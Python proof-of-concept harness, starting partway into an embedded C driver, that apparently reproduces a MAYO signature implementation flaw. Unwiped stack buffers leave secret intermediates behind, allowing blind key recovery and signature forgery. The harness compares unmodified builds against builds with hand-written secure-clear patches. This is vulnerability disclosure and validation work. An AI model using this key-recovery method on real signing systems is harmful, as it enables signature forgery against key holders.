           CRYPTO_ALGNAME, NSIGS_NEEDED, dead_lens[0], esk_dead_bytes,
           pt_found, pt_total, pt_min_col,
           pv_found, pv_total, pv_min_col,
           pv0_found, pv0_total,
           esk_p1vt_found, esk_p1vt_total, esk_full_rows,
           rand_ctl_found, prefill_blind_hits,
           blind_vinegars_ok, hit_array,
           vinegar_nibbles_matched, NSIGS_NEEDED * K * V,
           o_rank, o_nibbles_matched, V * O_,
           forge_sign_rc, forge_open_rc, forge_msg_match,
           pk_hex, sm0_hex, esk_sig_hex, all_outputs_hex);
    return 0;
}
"""


def sha256_file(path: Path) -> str:
    return hashlib.sha256(path.read_bytes()).hexdigest()


def probe_capabilities(gcc_bin: str, work: Path) -> dict:
    p_c = work / "probe_pthread.c"
    p_b = work / "probe_pthread"
    p_c.write_text(
        "#define _GNU_SOURCE\n"
        "#include <pthread.h>\n"
        "#include <stdlib.h>\n"
        "static void *fn(void *a){return a;}\n"
        "int main(void){\n"
        "  void *s=NULL; if(posix_memalign(&s,4096,1<<20)!=0) return 1;\n"
        "  pthread_attr_t at; pthread_attr_init(&at);\n"
        "  if(pthread_attr_setstack(&at,s,1<<20)!=0) return 2;\n"
        "  pthread_t t; if(pthread_create(&t,&at,fn,0)!=0) return 3;\n"
        "  pthread_join(t,0); pthread_attr_destroy(&at); free(s); return 0;\n"
        "}\n"
    )
    rp = subprocess.run(
        [gcc_bin, "-O1", "-pthread", str(p_c), "-o", str(p_b)],
        capture_output=True,
    )
    pthread_ok = (
        rp.returncode == 0
        and subprocess.run([str(p_b)], capture_output=True).returncode == 0
    )

    arch = platform.machine().lower()
    cpuinfo = (
        Path("/proc/cpuinfo").read_text(errors="ignore").lower()
        if Path("/proc/cpuinfo").is_file()
        else ""
    )
    has_avx2 = False
    has_aesni = False
    if arch in ("x86_64", "amd64"):
        if "avx2" in cpuinfo:
            ac = work / "probe_avx2.c"
            ab = work / "probe_avx2"
            ac.write_text(
                "#include <immintrin.h>\n"
                "int main(void){__m256i z=_mm256_setzero_si256();return _mm256_movemask_epi8(z);}\n"
            )
            ra = subprocess.run(
                [gcc_bin, "-std=c99", "-mavx2", str(ac), "-o", str(ab)],
                capture_output=True,
            )
            has_avx2 = (
                ra.returncode == 0
                and subprocess.run([str(ab)], capture_output=True).returncode == 0
            )
        if "aes" in cpuinfo:
            nc = work / "probe_aesni.c"
            nb = work / "probe_aesni"
            nc.write_text(
                "#include <wmmintrin.h>\n"
                "int main(void){__m128i z=_mm_setzero_si128();z=_mm_aesenc_si128(z,z);return _mm_cvtsi128_si32(z)&0;}\n"
            )
            rn = subprocess.run(
                [gcc_bin, "-std=c99", "-maes", "-mssse3", str(nc), "-o", str(nb)],
                capture_output=True,
            )
            has_aesni = (
                rn.returncode == 0
                and subprocess.run([str(nb)], capture_output=True).returncode == 0
            )

    return {
        "arch": arch,
        "pthread_stack_ok": pthread_ok,
        "has_avx2": has_avx2,
        "has_aesni": has_aesni,
    }


def check_pins_and_sources(pdftotext_bin: str) -> dict:
    spec_sha = sha256_file(SPEC_PDF)
    pdf_text = subprocess.check_output([pdftotext_bin, str(SPEC_PDF), "-"], text=True)
    pages = pdf_text.split("\f")
    page15 = pages[14] if len(pages) >= 15 else ""
    page21 = pages[20] if len(pages) >= 21 else ""

    spec_anchors = {
        "spec_sha256_match": spec_sha == PINNED_SPEC_SHA256,
        "page15_alg7_sign_s_formula": (
            "Algorithm 7 MAYO.Sign(esk, M)" in page15
            and "(vi + Ox[i ∗ o : (i + 1) ∗ o])" in page15
        ),
        "page21_sec3_common_c_package": (
            "Chapter 3" in page21
            and "The implementations 1-5 are delivered in a common code package"
            in " ".join(page21.split())
        ),
    }

    c_hashes_ok = {}
    for rel, expected in PINNED_C_FILES_ALL5.items():
        c_hashes_ok[rel] = all(
            (PKG / tree / rel).is_file() and sha256_file(PKG / tree / rel) == expected
            for tree in C_TREES
        )

    target_cmake_ok = all(
        (PKG / tree / ".cmake/target.cmake").is_file()
        and sha256_file(PKG / tree / ".cmake/target.cmake") == expected
        for tree, expected in PINNED_TARGET_CMAKE.items()
    )

    gen_text = (REF_TREE / "src/generic/generic_arithmetic.h").read_text()
    gen_lines = gen_text.splitlines()
    arith_lines = (REF_TREE / "src/arithmetic.h").read_text().splitlines()
    mayo_lines = (REF_TREE / "src/mayo.c").read_text().splitlines()
    cmake_lines = (REF_TREE / "src/CMakeLists.txt").read_text().splitlines()

    source_anchors = {
        "generic_arithmetic_zero_secure_clears": "mayo_secure_clear" not in gen_text,
        "compute_M_and_VPV_unwiped_Pv_line_251_265": (
            "void compute_M_and_VPV(" in gen_lines[251]
            and "uint64_t Pv[V_MAX * K_MAX * M_VEC_LIMBS_MAX] = {0};" in gen_lines[261]
            and gen_lines[264].strip() == "}"
        ),
        "compute_M_and_VPV_implicit_unwiped_Pv_Pt_line_290_328": (
            "void compute_M_and_VPV_implicit(" in gen_lines[289]
            and "uint64_t Pv[V_MAX * K_MAX * M_VEC_LIMBS_MAX] = {0}; // P1 * V^t"
            in gen_lines[296]
            and "uint64_t Pt[V_MAX * K_MAX * M_VEC_LIMBS_MAX] = {0}; // P1^t * V^t"
            in gen_lines[297]
            and "Pv[i] ^= Pt[i];" in gen_lines[323]
            and gen_lines[328].strip() == "}"
        ),
        "vector_backend_clears_VKtmp_line_309_311": (
            "mayo_secure_clear(VKtmp, sizeof(VKtmp));" in arith_lines[308]
            and "mayo_secure_clear(O_multabs, sizeof(O_multabs));" in arith_lines[309]
            and "mayo_secure_clear(V_multabs, sizeof(V_multabs));" in arith_lines[310]
        ),
        "generic_branch_delegates_without_clear_line_340_366": (
            "#else /* the generic and m4 backends */" in arith_lines[339]
            and "compute_M_and_VPV(p, Vdec, P2_or_L, P1, Mtmp, VPV);" in arith_lines[347]
            and "compute_M_and_VPV_implicit(p, Vdec, P2_or_L, P1, O, lambda, Mtmp, VPV);"
            in arith_lines[362]
        ),
        "mayo_c_compute_rhs_temp_and_sign_epilogue_clears": (
            "uint64_t temp[M_VEC_LIMBS_MAX] = {0};" in mayo_lines[61]
            and "unsigned char y[M_MAX];" in mayo_lines[416]
            and "unsigned char x[K_MAX * N_MAX];" in mayo_lines[420]
            and "m_calculate_M_and_VPV(p, P1, P2_or_L, sk->O, Vdec, lambda, use_l,"
            in mayo_lines[504]
            and "mayo_secure_clear(V, sizeof(V));" in mayo_lines[548]
            and "mayo_secure_clear(Mtmp, sizeof(Mtmp));" in mayo_lines[553]
        ),
        "cmake_ref_and_opt_select_src_generic_line_53_55": (
            "set(INC_PLATFORM ${PROJECT_SOURCE_DIR}/src/generic)"
            in "\n".join(cmake_lines[52:56])
        ),
    }

    return {
        "spec_sha256": spec_sha,
        "spec_anchors": spec_anchors,
        "c_trees_checked": len(C_TREES),
        "pinned_c_files_all5": c_hashes_ok,
        "pinned_target_cmake_all5": target_cmake_ok,
        "source_anchors": source_anchors,
        "all_ok": (
            all(spec_anchors.values())
            and all(c_hashes_ok.values())
            and target_cmake_ok
            and all(source_anchors.values())
        ),
    }


def make_repaired_sources(work: Path) -> tuple[Path, Path]:
    """Build a hand-written local analogue of upstream ddd28a41fdf3a2, not its diff."""
    rep_gen_dir = work / "repaired_generic"
    rep_gen_dir.mkdir(parents=True, exist_ok=True)
    for hdr in (REF_TREE / "src/generic").iterdir():
        if hdr.is_file():
            shutil.copy2(hdr, rep_gen_dir / hdr.name)

    gen_src = (REF_TREE / "src/generic/generic_arithmetic.h").read_text()
    t1 = (
        "    P1_times_Vt(p, P1, Vdec, Pv);\n"
        "    mul_add_mat_x_m_mat(PARAM_m_vec_limbs(p), Vdec, Pv, VP1V, param_k, param_v, param_k);\n"
        "}"
    )
    r1 = (
        "    P1_times_Vt(p, P1, Vdec, Pv);\n"
        "    mul_add_mat_x_m_mat(PARAM_m_vec_limbs(p), Vdec, Pv, VP1V, param_k, param_v, param_k);\n"
        "    mayo_secure_clear(Pv, sizeof(Pv));\n"
        "}"
    )
    t2 = (
        "    Wt_times_O(p, Pv, O, M);                                                     // M = V * (P1 + P1^t) * O\n"
        "    mul_add_mat_x_m_mat(m_vec_limbs, Vdec, P2, M, param_k, param_v, param_o);    // M += V * P2\n"
        "}"
    )
    r2 = (
        "    Wt_times_O(p, Pv, O, M);                                                     // M = V * (P1 + P1^t) * O\n"
        "    mul_add_mat_x_m_mat(m_vec_limbs, Vdec, P2, M, param_k, param_v, param_o);    // M += V * P2\n"
        "    mayo_secure_clear(Pv, sizeof(Pv));\n"
        "    mayo_secure_clear(Pt, sizeof(Pt));\n"
        "}"
    )
    if t1 not in gen_src or t2 not in gen_src:
        raise RuntimeError("failed to locate generic_arithmetic.h patch anchors")
    patched_gen = "#include <mem.h>\n" + gen_src.replace(t1, r1, 1).replace(t2, r2, 1)
    (rep_gen_dir / "generic_arithmetic.h").write_text(patched_gen)

    mayo_src = (REF_TREE / "src/mayo.c").read_text()
    tm1 = (
        "    // compute y\n"
        "    for (int i = 0; i < PARAM_m(p); i+=2)\n"
        "    {\n"
        "        y[i]   = t[i]   ^ (temp_bytes[MAYO_LIMB_BYTE(i/2)] & 0xF);\n"
        "        y[i+1] = t[i+1] ^ (temp_bytes[MAYO_LIMB_BYTE(i/2)] >> 4);\n"
        "    }\n"
        "}"
    )
    rm1 = tm1[:-1] + "    mayo_secure_clear(temp, sizeof(temp));\n}"
    tm2 = "    mayo_secure_clear(Mtmp, sizeof(Mtmp));\n    return ret;"
    rm2 = (
        "    mayo_secure_clear(Mtmp, sizeof(Mtmp));\n"
        "    mayo_secure_clear(y, sizeof(y));\n"
        "    mayo_secure_clear(x, sizeof(x));\n"
        "    return ret;"
    )
    if tm1 not in mayo_src or tm2 not in mayo_src:
        raise RuntimeError("failed to locate mayo.c patch anchors")
    rep_mayo_c = work / "repaired_mayo.c"
    rep_mayo_c.write_text(mayo_src.replace(tm1, rm1, 1).replace(tm2, rm2, 1))
    return rep_gen_dir, rep_mayo_c


def build_and_run_matrix(gcc_bin: str, work: Path, caps: dict) -> dict:
    drv_c = work / "witness_driver.c"
    drv_c.write_text(WITNESS_DRIVER_C)
    rep_gen_dir, rep_mayo_c = make_repaired_sources(work)

    base_cflags = [
        "-O3",
        "-funroll-loops",
        "-fvisibility=hidden",
        "-fno-strict-aliasing",
        "-std=gnu99",
    ]
    common_incs = [
        f"-I{REF_TREE}/include",
        f"-I{REF_TREE}/src",
        f"-I{REF_TREE}/src/common",
    ]

    # 1. Compile shared common objects once in parallel
    common_jobs = [
        ("fips202.o", [*base_cflags, *common_incs, "-c", str(REF_TREE / "src/common/fips202.c")]),
        ("aes_c.o", [*base_cflags, *common_incs, "-c", str(REF_TREE / "src/common/aes_c.c")]),
        ("mem.o", [*base_cflags, *common_incs, "-c", str(REF_TREE / "src/common/mem.c")]),
        (
            "ref_params.o",
            [
                *base_cflags, *common_incs, "-DMAYO_BUILD_TYPE_REF", "-DENABLE_PARAMS_DYNAMIC",
                f"-I{REF_TREE}/src/generic", "-c", str(REF_TREE / "src/params.c"),
            ],
        ),
        (
            "unmod_ref_mayo.o",
            [
                *base_cflags, *common_incs, "-DMAYO_BUILD_TYPE_REF", "-DENABLE_PARAMS_DYNAMIC",
                f"-I{REF_TREE}/src/generic", "-c", str(REF_TREE / "src/mayo.c"),
            ],
        ),
        (
            "unmod_ref_arith.o",
            [
                *base_cflags, *common_incs, "-DMAYO_BUILD_TYPE_REF", "-DENABLE_PARAMS_DYNAMIC",
                f"-I{REF_TREE}/src/generic", "-c", str(REF_TREE / "src/arithmetic.c"),
            ],
        ),
        (
            "rep_ref_mayo.o",
            [
                *base_cflags, *common_incs, "-DMAYO_BUILD_TYPE_REF", "-DENABLE_PARAMS_DYNAMIC",
                f"-I{rep_gen_dir}", "-c", str(rep_mayo_c),
            ],
        ),
        (
            "rep_ref_arith.o",
            [
                *base_cflags, *common_incs, "-DMAYO_BUILD_TYPE_REF", "-DENABLE_PARAMS_DYNAMIC",
                f"-I{rep_gen_dir}", "-c", str(REF_TREE / "src/arithmetic.c"),
            ],
        ),
    ]
    if caps["has_aesni"]:
        common_jobs.append((
            "aes128ctr.o",
            [
                *base_cflags, *common_incs, "-DENABLE_AESNI", "-maes", "-mssse3",
                "-c", str(OPT_TREE / "src/common/aes128ctr.c"),
            ],
        ))

    def _compile_obj(item: tuple[str, list[str]]) -> Path:
        out_name, flags = item
        out_p = work / out_name
        subprocess.run([gcc_bin, *flags, "-o", str(out_p)], check=True, capture_output=True)
        return out_p

    with ThreadPoolExecutor(max_workers=8) as pool:
        list(pool.map(_compile_obj, common_jobs))

    ref_common_objs = [
        str(work / "fips202.o"),
        str(work / "aes_c.o"),
        str(work / "mem.o"),
        str(work / "ref_params.o"),
    ]
    opt_aes_flags = ["-DENABLE_AESNI", "-maes", "-mssse3"] if caps["has_aesni"] else []
    opt_common_objs = [
        str(work / "fips202.o"),
        str(work / "aes_c.o"),
        str(work / "mem.o"),
        *([str(work / "aes128ctr.o")] if caps["has_aesni"] else []),
    ]

    # 2. Define binary build + execution matrix
    cases: list[tuple[str, list[str]]] = []
    for s in (1, 2):
        vdir = f"mayo_{s}"
        vname = f"MAYO_{s}"
        cases.append((
            f"unmod_ref_mayo_{s}",
            [
                *base_cflags, "-pthread", *common_incs,
                "-DMAYO_BUILD_TYPE_REF", "-DENABLE_PARAMS_DYNAMIC", f"-DMDES_SET={s}",
                f"-I{REF_TREE}/src/{vdir}", f"-I{REF_TREE}/src/generic",
                str(REF_TREE / f"src/{vdir}/api.c"), str(drv_c),
                str(work / "unmod_ref_mayo.o"), str(work / "unmod_ref_arith.o"),
                *ref_common_objs,
            ],
        ))
        cases.append((
            f"repaired_ref_mayo_{s}",
            [
                *base_cflags, "-pthread", *common_incs,
                "-DMAYO_BUILD_TYPE_REF", "-DENABLE_PARAMS_DYNAMIC", f"-DMDES_SET={s}",
                f"-I{REF_TREE}/src/{vdir}", f"-I{rep_gen_dir}",
                str(REF_TREE / f"src/{vdir}/api.c"), str(drv_c),
                str(work / "rep_ref_mayo.o"), str(work / "rep_ref_arith.o"),
                *ref_common_objs,
            ],
        ))
        cases.append((
            f"unmod_opt_mayo_{s}",
            [
                *base_cflags, "-pthread",
                f"-I{OPT_TREE}/include", f"-I{OPT_TREE}/src", f"-I{OPT_TREE}/src/common",
                "-DMAYO_BUILD_TYPE_OPT", f"-DMAYO_VARIANT={vname}", f"-DMDES_SET={s}",
                *opt_aes_flags,
                f"-I{OPT_TREE}/src/{vdir}", f"-I{OPT_TREE}/src/generic",
                str(OPT_TREE / "src/mayo.c"), str(OPT_TREE / "src/params.c"),
                str(OPT_TREE / "src/arithmetic.c"), str(OPT_TREE / f"src/{vdir}/api.c"),
                str(drv_c), *opt_common_objs,
            ],
        ))
        cases.append((
            f"repaired_opt_mayo_{s}",
            [
                *base_cflags, "-pthread",
                f"-I{OPT_TREE}/include", f"-I{OPT_TREE}/src", f"-I{OPT_TREE}/src/common",
                "-DMAYO_BUILD_TYPE_OPT", f"-DMAYO_VARIANT={vname}", f"-DMDES_SET={s}",
                *opt_aes_flags,
                f"-I{OPT_TREE}/src/{vdir}", f"-I{rep_gen_dir}",
                str(rep_mayo_c), str(OPT_TREE / "src/params.c"),
                str(OPT_TREE / "src/arithmetic.c"), str(OPT_TREE / f"src/{vdir}/api.c"),
                str(drv_c), *opt_common_objs,
            ],
        ))

    if caps["has_avx2"]:
        cases.append((
            "avx2_ctrl_mayo_1",
            [
                *base_cflags, "-pthread",
                f"-I{AVX2_TREE}/include", f"-I{AVX2_TREE}/src", f"-I{AVX2_TREE}/src/common",
                "-DMAYO_BUILD_TYPE_AVX2", "-DMAYO_AVX", "-DMAYO_VARIANT=MAYO_1",
                "-DMDES_SET=1", "-mavx2", *opt_aes_flags,
                f"-I{AVX2_TREE}/src/mayo_1", f"-I{AVX2_TREE}/src/AVX2",
                f"-I{AVX2_TREE}/src/generic",
                str(AVX2_TREE / "src/mayo.c"), str(AVX2_TREE / "src/params.c"),
                str(AVX2_TREE / "src/arithmetic.c"), str(AVX2_TREE / "src/mayo_1/api.c"),
                str(drv_c), *opt_common_objs,
            ],
        ))

    def _build_and_run(item: tuple[str, list[str]]) -> tuple[str, dict]:
        name, flags = item
        exe = work / f"bin_{name}"
        subprocess.run([gcc_bin, *flags, "-o", str(exe)], check=True, capture_output=True)
        proc = subprocess.run([str(exe)], check=True, capture_output=True, text=True)
        return name, json.loads(proc.stdout.strip())

    with ThreadPoolExecutor(max_workers=8) as pool:
        runs = dict(pool.map(_build_and_run, cases))

    # 3. Validate gates across unmodified, AVX2 control, and repaired controls
    unmod_names = (
        "unmod_ref_mayo_1",
        "unmod_opt_mayo_1",
        "unmod_ref_mayo_2",
        "unmod_opt_mayo_2",
    )
    unmod_ok = {}
    esk_residue_required = {name: name != "unmod_ref_mayo_2" for name in unmod_names}
    for uname in unmod_names:
        r = runs[uname]
        # Reference MAYO-2 ESK residue is layout-dependent and is not claimed.
        esk_gate = r["esk_p1vt_found"] > 0 if esk_residue_required[uname] else True
        unmod_ok[uname] = (
            (r["pt_found"] > 0 or r["pv_found"] > 0)
            and max(r["pt_min_col"], r["pv_min_col"]) >= 20
            and esk_gate
            and r["rand_ctl_found"] == 0
            and r["prefill_blind_hits"] == 0
            and r["blind_vinegars_ok"] == 1
            and r["vinegar_nibbles_matched"] == r["vinegar_nibbles_total"]
            and r["o_nibbles_matched"] == r["o_nibbles_total"]
            and r["forge_sign_rc"] == 0
            and r["forge_open_rc"] == 0
            and r["forge_msg_match"] == 1
        )

    repaired_ok = {}
    for s in (1, 2):
        for kind in ("ref", "opt"):
            u = runs[f"unmod_{kind}_mayo_{s}"]
            c = runs[f"repaired_{kind}_mayo_{s}"]
            repaired_ok[f"repaired_{kind}_mayo_{s}"] = (
                c["pt_found"] == 0
                and c["pv_found"] == 0
                and c["pv0_found"] == 0
                and c["esk_p1vt_found"] == 0
                and c["rand_ctl_found"] == 0
                and c["prefill_blind_hits"] == 0
                and c["blind_vinegars_ok"] == 0
                and c["forge_msg_match"] == 0
                and c["all_outputs_digest64"] == u["all_outputs_digest64"]
            )

    avx2_ok = True
    if caps["has_avx2"]:
        a = runs["avx2_ctrl_mayo_1"]
        avx2_ok = (
            a["pt_found"] == 0
            and a["pv_found"] == 0
            and a["pv0_found"] == 0
            and a["esk_p1vt_found"] == 0
            and a["rand_ctl_found"] == 0
            and a["prefill_blind_hits"] == 0
            and a["blind_vinegars_ok"] == 0
            and a["forge_msg_match"] == 0
        )

    core_ok = all(unmod_ok.values()) and all(repaired_ok.values())
    return {
        "runs": runs,
        "unmodified_witness_gates": unmod_ok,
        "esk_residue_required": esk_residue_required,
        "repaired_control_gates": repaired_ok,
        "avx2_tested": caps["has_avx2"],
        "avx2_control_ok": avx2_ok,
        "core_ok": core_ok,
        "ok": core_ok and avx2_ok,
    }


def main() -> int:
    ap = argparse.ArgumentParser(
        description="Reproduce MAYO-13 generic signing dead-stack residue and blind key-recovery witness"
    )
    ap.add_argument("--json", action="store_true", help="Print full JSON summary")
    ap.add_argument("--output", type=Path, default=None, help="Optional JSON output path")
    args = ap.parse_args()

    t0 = time.monotonic()
    gcc_bin = shutil.which("gcc")
    pdftotext_bin = shutil.which("pdftotext")
    if not gcc_bin or not pdftotext_bin:
        reason = "missing gcc" if not gcc_bin else "missing pdftotext"
        summary = {"candidate": CANDIDATE, "status": "SKIP", "reason": reason}
        if args.output:
            args.output.parent.mkdir(parents=True, exist_ok=True)
            args.output.write_text(json.dumps(summary, indent=2) + "\n")
        print(f"SKIP {CANDIDATE}: {reason}")
        return 77

    with tempfile.TemporaryDirectory(prefix="mayo13_") as td:
        work = Path(td)
        caps = probe_capabilities(gcc_bin, work)
        if not caps["pthread_stack_ok"]:
            reason = "POSIX pthread_attr_setstack unavailable"
            summary = {"candidate": CANDIDATE, "status": "SKIP", "reason": reason}
            if args.output:
                args.output.parent.mkdir(parents=True, exist_ok=True)
                args.output.write_text(json.dumps(summary, indent=2) + "\n")
            print(f"SKIP {CANDIDATE}: {reason}")
            return 77

        pins = check_pins_and_sources(pdftotext_bin)
        matrix = build_and_run_matrix(gcc_bin, work, caps)

    all_ok = pins["all_ok"] and matrix["ok"]
    if not pins["all_ok"] or not matrix["core_ok"] or (
        matrix["avx2_tested"] and not matrix["avx2_control_ok"]
    ):
        status = "FAIL"
    elif not matrix["avx2_tested"]:
        status = "PASS_WITH_SKIP"
    else:
        status = "PASS"
    summary = {
        "candidate": CANDIDATE,
        "status": status,
        "skips": [] if matrix["avx2_tested"] else ["optional AVX2 vector control: host AVX2 unavailable"],
        "elapsed_seconds": round(time.monotonic() - t0, 2),
        "host_capabilities": caps,
        "spec_and_sources": pins,
        "dead_stack_and_blind_recovery": matrix,
    }
    if args.output:
        args.output.parent.mkdir(parents=True, exist_ok=True)
        args.output.write_text(json.dumps(summary, indent=2) + "\n")
    if args.json:
        print(json.dumps(summary, indent=2))
    else:
        r = matrix["runs"]
        rm1 = r["unmod_ref_mayo_1"]
        om1 = r["unmod_opt_mayo_1"]
        rm2 = r["unmod_ref_mayo_2"]
        om2 = r["unmod_opt_mayo_2"]
        avx_tag = "AVX2=0/0" if matrix["avx2_tested"] else "AVX2=skipped"
        print(
            f"{summary['status']} {CANDIDATE}: 5/5 C trees + spec pinned; "
            f"MAYO-1 REF(Pt={rm1['pt_found']}/{rm1['pt_total']},Pv={rm1['pv_found']}/{rm1['pv_total']},"
            f"ESK={rm1['esk_p1vt_found']}/{rm1['esk_p1vt_total']},O={rm1['o_nibbles_matched']}/{rm1['o_nibbles_total']},open={rm1['forge_open_rc']}) "
            f"OPT(Pt={om1['pt_found']}/{om1['pt_total']},Pv={om1['pv_found']}/{om1['pv_total']},"
            f"ESK={om1['esk_p1vt_found']}/{om1['esk_p1vt_total']},O={om1['o_nibbles_matched']}/{om1['o_nibbles_total']},open={om1['forge_open_rc']}); "
            f"MAYO-2 3-sig REF(Pv={rm2['pv_found']}/{rm2['pv_total']},O={rm2['o_nibbles_matched']}/{rm2['o_nibbles_total']},open={rm2['forge_open_rc']}) "
            f"OPT(Pv={om2['pv_found']}/{om2['pv_total']},ESK={om2['esk_p1vt_found']}/{om2['esk_p1vt_total']},O={om2['o_nibbles_matched']}/{om2['o_nibbles_total']},open={om2['forge_open_rc']}); "
            f"{avx_tag}, 4/4 mayo_secure_clear controls=0/0 ({summary['elapsed_seconds']}s)"
        )
    return 0 if all_ok else 1


if __name__ == "__main__":
    raise SystemExit(main())
